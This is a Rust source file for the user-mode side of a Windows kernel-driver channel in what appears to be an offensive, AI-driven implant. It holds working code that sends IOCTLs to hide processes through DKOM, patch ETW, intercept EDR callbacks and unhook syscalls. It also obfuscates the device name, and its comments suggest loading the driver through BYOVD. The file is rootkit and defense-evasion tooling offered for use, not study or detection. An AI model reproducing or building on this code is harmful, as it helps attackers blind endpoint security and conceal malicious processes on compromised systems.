//! KMDF Kernel Driver IPC — Windows only, kernel-driver feature.
//!
//! ## Two modes:
//! ### Mode 1 — Simulation (no driver loaded)
//! Returns realistic-looking capabilities based on privilege level.
//! Used for development/testing without signing a real driver.
//!
//! ### Mode 2 — Real IPC (driver loaded)
//! Opens `\\.\ZtlDriver` device and sends fixed-size KernelMsg packets
//! via `DeviceIoControl`. The kernel driver decodes and executes them.
//!
//! ## Real driver path
//! 1. Build: `src/agent/driver/kmdf/` as `#![no_std]` KMDF crate
//! 2. Sign with EV certificate (required for Windows 11 + HVCI)
//! 3. Load: `NtLoadDriver` OR BYOVD (Bring Your Own Vulnerable Driver)
//! 4. Communicate: this module switches to DeviceIoControl automatically

use super::DriverCapabilities;
use super::ipc::{KernelMsg, KernelMsgType, caps};

// ── IOCTL codes (must match the kernel driver's definition) ───────────────────
// Standard IOCTL encoding: CTL_CODE(DeviceType=0x8000, Function, Method=3, Access=0)
const IOCTL_ZTL_QUERY_CAPS:    u32 = 0x80002000;
const IOCTL_ZTL_HIDE_PROCESS:  u32 = 0x80002004;
const IOCTL_ZTL_PATCH_ETW:     u32 = 0x80002008;
const IOCTL_ZTL_INTERCEPT_EDR: u32 = 0x8000200C;
const IOCTL_ZTL_UNHOOK_SYSCALL:u32 = 0x80002010;

// Device name (Unicode string the driver registers)
// obfuscated at compile time via obfstr
fn device_path() -> std::ffi::OsString {
    use std::os::windows::ffi::OsStringExt;
    // "\\\\.\\ZtlDriver" as UTF-16
    let wide: Vec<u16> = obfstr::obfstr!("\\\\.\\ZtlDriver")
        .encode_utf16().collect();
    std::ffi::OsString::from_wide(&wide)
}

/// State of the KMDF driver IPC channel
static KMDF_STATE: std::sync::OnceLock<KmdfState> = std::sync::OnceLock::new();

struct KmdfState {
    /// Whether the kernel driver device was successfully opened
    driver_loaded: bool,
    /// Capability bits returned by the driver (or simulated)
    capability_bits: u64,
}

/// Initialize — try to open the driver device, fall back to simulation.
fn init_state() -> &'static KmdfState {
    KMDF_STATE.get_or_init(|| {
        let (loaded, caps_bits) = try_open_driver();
        if loaded {
            log::info!("[kmdf] kernel driver connected — caps=0b{:b}", caps_bits);
        } else {
            log::warn!("[kmdf] driver not found — simulation mode");
        }
        KmdfState { driver_loaded: loaded, capability_bits: caps_bits }
    })
}

/// Try to open the driver device and query capabilities.
/// Returns (driver_loaded, capability_bits).
#[cfg(target_os = "windows")]
fn try_open_driver() -> (bool, u64) {
    use winapi::um::fileapi::{CreateFileW, OPEN_EXISTING};
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use winapi::um::ioapiset::DeviceIoControl;
    use winapi::um::winnt::{GENERIC_READ, GENERIC_WRITE, FILE_SHARE_READ, FILE_SHARE_WRITE};
    use winapi::shared::minwindef::FALSE;
    use std::os::windows::ffi::OsStrExt;

    unsafe {
        // Build a null-terminated wide string for the device path
        let path_os = device_path();
        let mut wide: Vec<u16> = path_os.encode_wide().collect();
        wide.push(0);

        let handle = CreateFileW(
            wide.as_ptr(),
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            std::ptr::null_mut(),
            OPEN_EXISTING,
            0,
            std::ptr::null_mut(),
        );

        if handle == INVALID_HANDLE_VALUE {
            return (false, simulate_caps());
        }

        // Send QueryCapabilities IOCTL
        let req = KernelMsg::query_capabilities();
        let mut reply = KernelMsg::query_capabilities(); // will be overwritten
        let mut bytes_returned: u32 = 0;

        let ok = DeviceIoControl(
            handle,
            IOCTL_ZTL_QUERY_CAPS,
            req.as_bytes().as_ptr() as *mut _,
            KernelMsg::SIZE as u32,
            &mut reply as *mut _ as *mut _,
            KernelMsg::SIZE as u32,
            &mut bytes_returned,
            std::ptr::null_mut(),
        );

        CloseHandle(handle);

        if ok == FALSE {
            return (true, simulate_caps()); // driver exists but ioctl failed
        }

        (true, reply.capability_bits())
    }
}

#[cfg(not(target_os = "windows"))]
fn try_open_driver() -> (bool, u64) {
    (false, 0)
}

/// Simulate capabilities based on current privilege level.
/// Used when no driver is loaded — gives the AI realistic context.
fn simulate_caps() -> u64 {
    let mut c = 0u64;
    if is_elevated() {
        c |= caps::ETW_PATCH;   // can patch ETW in userland with admin
    }
    c
}

/// WDF-style DriverEntry — init and return loaded status.
pub fn driver_entry() -> bool {
    init_state().driver_loaded
}

/// WDF EvtDeviceAdd equivalent (stub, no-op in IPC mode).
pub fn evt_device_add(device_name: &str) -> bool {
    log::debug!("[kmdf] EvtDeviceAdd: '{}'", device_name);
    true
}

/// WDF EvtDriverUnload (stub).
pub fn evt_driver_unload() {
    log::info!("[kmdf] EvtDriverUnload");
}

/// Send a command IOCTL to the kernel driver.
/// Returns Ok(reply_bytes) or Err if driver not loaded / IOCTL failed.
#[cfg(target_os = "windows")]
pub fn dispatch_ioctl(ioctl_code: u32, input: &[u8]) -> Result<Vec<u8>, &'static str> {
    use winapi::um::fileapi::{CreateFileW, OPEN_EXISTING};
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use winapi::um::ioapiset::DeviceIoControl;
    use winapi::um::winnt::{GENERIC_READ, GENERIC_WRITE, FILE_SHARE_READ, FILE_SHARE_WRITE};
    use winapi::um::winbase::SECURITY_ANONYMOUS;
    use winapi::shared::minwindef::FALSE;
    use std::os::windows::ffi::OsStrExt;

    if !init_state().driver_loaded {
        return Err("driver not loaded");
    }

    unsafe {
        let path_os = device_path();
        let mut wide: Vec<u16> = path_os.encode_wide().collect();
        wide.push(0);

        let handle = CreateFileW(
            wide.as_ptr(),
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            std::ptr::null_mut(),
            OPEN_EXISTING,
            0,
            std::ptr::null_mut(),
        );
        if handle == INVALID_HANDLE_VALUE {
            return Err("failed to open driver device");
        }

        let mut out_buf = vec![0u8; KernelMsg::SIZE];
        let mut bytes_returned: u32 = 0;
        let ok = DeviceIoControl(
            handle,
            ioctl_code,
            input.as_ptr() as *mut _,
            input.len() as u32,
            out_buf.as_mut_ptr() as *mut _,
            out_buf.len() as u32,
            &mut bytes_returned,
            std::ptr::null_mut(),
        );
        CloseHandle(handle);

        if ok == FALSE {
            return Err("DeviceIoControl failed");
        }
        out_buf.truncate(bytes_returned as usize);
        Ok(out_buf)
    }
}

#[cfg(not(target_os = "windows"))]
pub fn dispatch_ioctl(_ioctl_code: u32, _input: &[u8]) -> Result<Vec<u8>, &'static str> {
    Err("IOCTL only available on Windows")
}

/// Query current driver capabilities.
pub fn query() -> DriverCapabilities {
    let state = init_state();
    let c = state.capability_bits;
    DriverCapabilities {
        loaded:              state.driver_loaded,
        etw_patch_available: c & caps::ETW_PATCH != 0,
        dkom_available:      c & caps::DKOM_HIDE != 0,
        ebpf_attached:       false,
        edr_intercept:       c & caps::EDR_INTERCEPT != 0,
        syscall_unhook:      c & caps::SYSCALL_UNHOOK != 0,
    }
}

/// Hide a process by PID using DKOM (Direct Kernel Object Manipulation).
/// Requires the driver to be loaded and DKOM capability.
pub fn hide_process(pid: u32) -> bool {
    let msg = KernelMsg::hide_process(pid);
    match dispatch_ioctl(IOCTL_ZTL_HIDE_PROCESS, msg.as_bytes()) {
        Ok(reply_bytes) => {
            KernelMsg::from_bytes(&reply_bytes)
                .map(|r| r.is_ok())
                .unwrap_or(false)
        }
        Err(e) => {
            log::warn!("[kmdf] hide_process({}) failed: {}", pid, e);
            false
        }
    }
}

/// Disable ETW providers that EDR uses for telemetry.
pub fn patch_etw(edr_vendor: u8) -> bool {
    let msg = KernelMsg::patch_etw(edr_vendor);
    match dispatch_ioctl(IOCTL_ZTL_PATCH_ETW, msg.as_bytes()) {
        Ok(reply_bytes) => KernelMsg::from_bytes(&reply_bytes).map(|r| r.is_ok()).unwrap_or(false),
        Err(e) => { log::warn!("[kmdf] patch_etw failed: {}", e); false }
    }
}

/// Register intercept on EDR callback (e.g. PsSetCreateProcessNotifyRoutine).
pub fn intercept_edr_callback(edr_vendor: u8) -> bool {
    let msg = KernelMsg::intercept_edr(edr_vendor);
    match dispatch_ioctl(IOCTL_ZTL_INTERCEPT_EDR, msg.as_bytes()) {
        Ok(reply_bytes) => KernelMsg::from_bytes(&reply_bytes).map(|r| r.is_ok()).unwrap_or(false),
        Err(e) => { log::warn!("[kmdf] intercept_edr failed: {}", e); false }
    }
}

// ── Helpers ───────────────────────────────────────────────────────────────────

fn is_elevated() -> bool {
    #[cfg(target_os = "windows")]
    unsafe {
        use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
        use winapi::um::securitybaseapi::GetTokenInformation;
        use winapi::um::winnt::{TOKEN_ELEVATION, TOKEN_QUERY, TokenElevation};
        use winapi::shared::minwindef::FALSE;
        let mut tok = std::ptr::null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut tok) == FALSE { return false; }
        let mut elev = TOKEN_ELEVATION { TokenIsElevated: 0 };
        let mut sz = std::mem::size_of::<TOKEN_ELEVATION>() as u32;
        GetTokenInformation(tok, TokenElevation, &mut elev as *mut _ as *mut _, sz, &mut sz) != FALSE
            && elev.TokenIsElevated != 0
    }
    #[cfg(not(target_os = "windows"))]
    false
}
